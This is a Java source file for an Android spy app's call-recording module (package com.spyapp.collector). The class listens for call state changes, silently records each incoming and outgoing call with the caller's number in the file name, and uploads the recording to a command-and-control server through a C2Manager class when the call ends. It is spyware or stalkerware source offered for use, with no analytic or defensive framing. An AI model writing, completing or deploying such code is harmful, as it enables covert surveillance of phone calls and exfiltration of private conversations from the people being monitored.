package com.spyapp.collector;

import android.Manifest;
import android.content.Context;
import android.content.pm.PackageManager;
import android.media.MediaRecorder;
import android.telephony.PhoneStateListener;
import android.telephony.TelephonyManager;
import android.util.Log;
import androidx.core.app.ActivityCompat;
import com.spyapp.crypto.C2Manager;
import java.io.File;

/**
 * Call Recording Collector
 * Monitors phone state and records incoming/outgoing calls
 */
public class CallRecordCollector extends PhoneStateListener {
    
    private static final String TAG = "CallRecordCollector";
    private final Context context;
    private final C2Manager c2Manager;
    private MediaRecorder recorder;
    private File recordingFile;
    private boolean isRecording = false;
    
    public CallRecordCollector(Context context, C2Manager c2Manager) {
        this.context = context;
        this.c2Manager = c2Manager;
        
        // Register phone state listener
        TelephonyManager telephonyManager = (TelephonyManager) context.getSystemService(Context.TELEPHONY_SERVICE);
        if (ActivityCompat.checkSelfPermission(context, Manifest.permission.READ_PHONE_STATE) 
            == PackageManager.PERMISSION_GRANTED) {
            telephonyManager.listen(this, PhoneStateListener.LISTEN_CALL_STATE);
        }
    }
    
    @Override
    public void onCallStateChanged(int state, String phoneNumber) {
        super.onCallStateChanged(state, phoneNumber);
        
        switch (state) {
            case TelephonyManager.CALL_STATE_OFFHOOK:
                // Call started (answered or dialing)
                startRecording(phoneNumber);
                break;
                
            case TelephonyManager.CALL_STATE_IDLE:
                // Call ended
                stopRecording();
                break;
        }
    }
    
    private void startRecording(String phoneNumber) {
        if (isRecording) return;
        
        if (!checkPermissions()) {
            Log.w(TAG, "Call recording permissions not granted");
            return;
        }
        
        try {
            recordingFile = new File(context.getExternalFilesDir(null),
                "call_" + phoneNumber + "_" + System.currentTimeMillis() + ".3gp");
            
            recorder = new MediaRecorder();
            recorder.setAudioSource(MediaRecorder.AudioSource.VOICE_CALL);
            recorder.setOutputFormat(MediaRecorder.OutputFormat.THREE_GPP);
            recorder.setAudioEncoder(MediaRecorder.AudioEncoder.AMR_NB);
            recorder.setOutputFile(recordingFile.getAbsolutePath());
            
            recorder.prepare();
            recorder.start();
            isRecording = true;
            
            Log.d(TAG, "Call recording started: " + phoneNumber);
            
        } catch (Exception e) {
            Log.e(TAG, "Failed to start call recording", e);
            isRecording = false;
            if (recorder != null) {
                try {
                    recorder.release();
                } catch (Exception ignored) {}
                recorder = null;
            }
        }
    }
    
    private void stopRecording() {
        if (!isRecording || recorder == null) return;
        
        try {
            recorder.stop();
            recorder.release();
            recorder = null;
            isRecording = false;
            
            Log.d(TAG, "Call recording stopped: " + recordingFile.getName());
            
            // Upload to C2
            c2Manager.uploadFile(recordingFile, "calls");
            
        } catch (Exception e) {
            Log.e(TAG, "Failed to stop call recording", e);
        }
    }
    
    private boolean checkPermissions() {
        return ActivityCompat.checkSelfPermission(context, Manifest.permission.RECORD_AUDIO) 
               == PackageManager.PERMISSION_GRANTED &&
               ActivityCompat.checkSelfPermission(context, Manifest.permission.READ_PHONE_STATE) 
               == PackageManager.PERMISSION_GRANTED;
    }
}
